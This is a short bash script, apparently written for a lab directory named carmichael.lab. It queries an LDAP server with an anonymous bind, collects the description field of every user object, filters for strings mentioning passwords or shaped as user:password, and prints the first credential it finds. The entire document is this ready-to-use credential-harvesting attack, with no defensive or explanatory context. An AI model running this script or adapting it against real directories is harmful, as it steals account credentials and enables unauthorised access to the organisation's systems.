#!/bin/bash

TARGET="${1:-${LDAP_TARGET:-directory.carmichael.lab}}"
BASE_DN="dc=carmichael,dc=local"

# Query every user object via ldapsearch against the directory,
# matching inetOrgPerson (OpenLDAP), person, or objectClass=user /
# sAMAccountName (Active Directory style), and pull their description
DESCRIPTIONS=$(ldapsearch -x -H "ldap://${TARGET}" \
    -b "${BASE_DN}" \
    "(|(objectClass=inetOrgPerson)(objectClass=person)(objectClass=user)(sAMAccountName=*))" \
    description 2>/dev/null \
    | grep "^description:" \
    | sed 's/^description: //')

# A credential-like description either explicitly mentions
# password/pass/credential/pwd, or is already shaped as user:password
RESULT=$(echo "${DESCRIPTIONS}" | grep -iE 'password|credential|pwd|pass'; \
         echo "${DESCRIPTIONS}" | grep -E '^[a-zA-Z0-9_.-]+:[^ ]+$')

RESULT=$(echo "${RESULT}" | grep -E '^[a-zA-Z0-9_.-]+:[^ ]+$' | head -n1)

echo "${RESULT}"
